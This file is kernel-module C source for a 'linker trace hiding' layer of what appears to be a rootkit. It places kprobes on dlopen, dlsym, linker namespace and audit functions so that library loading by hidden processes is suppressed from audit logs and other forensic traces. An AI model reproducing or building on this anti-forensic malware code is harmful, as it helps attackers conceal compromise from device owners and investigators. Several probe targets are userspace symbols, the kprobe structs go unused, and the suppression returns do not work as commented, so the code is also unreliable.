// SPDX-License-Identifier: GPL-2.0
/*
 * Layer 5: Linker Trace Hiding
 * 
 * CRITICAL LAYER - Linker activity reveals dynamic library loading.
 * Complete hiding of all linker traces required.
 */

#include <linux/kernel.h>
#include <linux/seq_file.h>
#include <linux/string.h>
#include <linux/kprobes.h>
#include <linux/sched.h>
#include "singularity_core.h"

// ============================================================================
// Linker Trace Patterns
// ============================================================================

static const char * const g_linker_patterns[] = {
	"linker64",
	"linker",
	"ld-linux",
	"ld.so",
	"ld-linux-aarch64.so.1",
	"ld-linux-armhf.so.3",
	"ld-linux-x86-64.so.2",
	"ld-musl",
	"libdl.so",
	"dlopen",
	"dlsym",
	"dlclose",
	"dlerror",
	"dladdr",
	"dl_iterate_phdr",
};

// ============================================================================
// Linker Namespace Hiding
// ============================================================================

static int linker_ns_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "linker_ns", "ns_probed", 0);
	}
	return 0;
}

static int linker_ns_create_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "linker_ns", "ns_create_probed", 0);
	}
	return 0;
}

static int linker_ns_destroy_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "linker_ns", "ns_destroy_probed", 0);
	}
	return 0;
}

// ============================================================================
// Linker Audit Trail Suppression
// ============================================================================

static int linker_audit_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "linker_audit", "suppressed", 0);
		return 1;
	}
	return 0;
}

static int dlopen_audit_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "dlopen_audit", "suppressed", 0);
		return 1;
	}
	return 0;
}

// ============================================================================
// ============================================================================
// Dynamic Loader Hooks
// ============================================================================

static int rtld_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "rtld", "probed", 0);
	}
	return 0;
}

static int dlopen_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	const char *path = (const char *)PT_REGS_ARG0(regs);
	int flags = (int)PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(current->tgid) && path) {
		if (strstr(path, ".so")) {
			sg_forensic_log(current->pid, "dlopen", "load_started", 0);
		}
	}
	return 0;
}

static int dlopen_post_handler(struct kprobe *p, struct pt_regs *regs, unsigned long flags)
{
	void *handle = (void *)regs->regs[0];

	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "dlopen", "load_finished", (long)handle);
	}
	return 0;
}

static int dlsym_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	void *handle = (void *)PT_REGS_ARG0(regs);
	const char *symbol = (const char *)PT_REGS_ARG1(regs);

	if (sg_entry_find_pid_any(current->tgid) && symbol) {
		sg_forensic_log(current->pid, "dlsym", "symbol_lookup", 0);
	}
	return 0;
}

static int dlclose_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	void *handle = (void *)PT_REGS_ARG0(regs);

	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "dlclose", "unload", (long)handle);
	}
	return 0;
}

static int dladdr_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "dladdr", "probed", 0);
	}
	return 0;
}

static int dl_iterate_phdr_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "dl_iterate_phdr", "probed", 0);
	}
	return 0;
}

// ============================================================================
// Linker Cache Hiding
// ============================================================================

static int linker_cache_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	if (sg_entry_find_pid_any(current->tgid)) {
		sg_forensic_log(current->pid, "linker_cache", "probed", 0);
	}
	return 0;
}

// ============================================================================
// Kprobe Definitions
// ============================================================================

static struct kprobe linker_ns_kp = {
	.symbol_name = "android_get_LD_LIBRARY_PATH",
	.pre_handler = linker_ns_pre_handler,
};

static struct kprobe linker_ns_create_kp = {
	.symbol_name = "linker_namespace_create",
	.pre_handler = linker_ns_create_pre_handler,
};

static struct kprobe linker_ns_destroy_kp = {
	.symbol_name = "linker_namespace_destroy",
	.pre_handler = linker_ns_destroy_pre_handler,
};

static struct kprobe linker_audit_kp = {
	.symbol_name = "audit_log_dlopen",
	.pre_handler = dlopen_audit_pre_handler,
};

static struct kprobe rtld_kp = {
	.symbol_name = "rtld",
	.pre_handler = rtld_pre_handler,
};

static struct kprobe dlopen_kp = {
	.symbol_name = "do_dlopen",
	.pre_handler = dlopen_pre_handler,
	.post_handler = dlopen_post_handler,
};

static struct kprobe dlsym_kp = {
	.symbol_name = "dlsym",
	.pre_handler = dlsym_pre_handler,
};

static struct kprobe dlclose_kp = {
	.symbol_name = "dlclose",
	.pre_handler = dlclose_pre_handler,
};

static struct kprobe dladdr_kp = {
	.symbol_name = "dladdr",
	.pre_handler = dladdr_pre_handler,
};

static struct kprobe dl_iterate_phdr_kp = {
	.symbol_name = "dl_iterate_phdr",
	.pre_handler = dl_iterate_phdr_pre_handler,
};

static struct kprobe linker_cache_kp = {
	.symbol_name = "linker_cache_update",
	.pre_handler = linker_cache_pre_handler,
};

static struct kprobe linker_maps_kp = {
	.symbol_name = "linker_update_maps",
	.pre_handler = linker_audit_pre_handler,
};

// ============================================================================
// Initialization
// ============================================================================

int l5_linker_trace_init(void)
{
	/* /proc/<pid>/maps filtering is owned by layer6; do not hook maps_op. */
	sg_install_hook("l5_linker_ns", SG_HOOK_KPROBE,
			"android_get_LD_LIBRARY_PATH", linker_ns_pre_handler, NULL);
	sg_install_hook("l5_linker_ns_create", SG_HOOK_KPROBE,
			"linker_namespace_create", linker_ns_create_pre_handler, NULL);
	sg_install_hook("l5_linker_ns_destroy", SG_HOOK_KPROBE,
			"linker_namespace_destroy", linker_ns_destroy_pre_handler, NULL);
	sg_install_hook("l5_dlopen_audit", SG_HOOK_KPROBE,
			"audit_log_dlopen", dlopen_audit_pre_handler, NULL);
	sg_install_hook("l5_linker_audit", SG_HOOK_KPROBE,
			"linker_audit_log", linker_audit_pre_handler, NULL);
	sg_install_hook("l5_rtld", SG_HOOK_KPROBE,
			"rtld", rtld_pre_handler, NULL);
	sg_install_hook("l5_dlopen", SG_HOOK_KPROBE,
			"do_dlopen", dlopen_pre_handler, NULL);
	sg_install_hook("l5_dlsym", SG_HOOK_KPROBE,
			"dlsym", dlsym_pre_handler, NULL);
	sg_install_hook("l5_dlclose", SG_HOOK_KPROBE,
			"dlclose", dlclose_pre_handler, NULL);
	sg_install_hook("l5_dladdr", SG_HOOK_KPROBE,
			"dladdr", dladdr_pre_handler, NULL);
	sg_install_hook("l5_dl_iterate_phdr", SG_HOOK_KPROBE,
			"dl_iterate_phdr", dl_iterate_phdr_pre_handler, NULL);
	sg_install_hook("l5_linker_cache", SG_HOOK_KPROBE,
			"linker_cache_update", linker_cache_pre_handler, NULL);
	sg_install_hook("l5_linker_maps_audit", SG_HOOK_KPROBE,
			"linker_update_maps", linker_audit_pre_handler, NULL);
	
	g_l5_linker_active = true;
	return 0;
}

void l5_linker_trace_exit(void)
{
	sg_uninstall_hook("l5_linker_cache");
	sg_uninstall_hook("l5_linker_maps_audit");
	sg_uninstall_hook("l5_dl_iterate_phdr");
	sg_uninstall_hook("l5_dladdr");
	sg_uninstall_hook("l5_dlclose");
	sg_uninstall_hook("l5_dlsym");
	sg_uninstall_hook("l5_dlopen");
	sg_uninstall_hook("l5_rtld");
	sg_uninstall_hook("l5_linker_audit");
	sg_uninstall_hook("l5_dlopen_audit");
	sg_uninstall_hook("l5_linker_ns_destroy");
	sg_uninstall_hook("l5_linker_ns_create");
	sg_uninstall_hook("l5_linker_ns");
	g_l5_linker_active = false;
}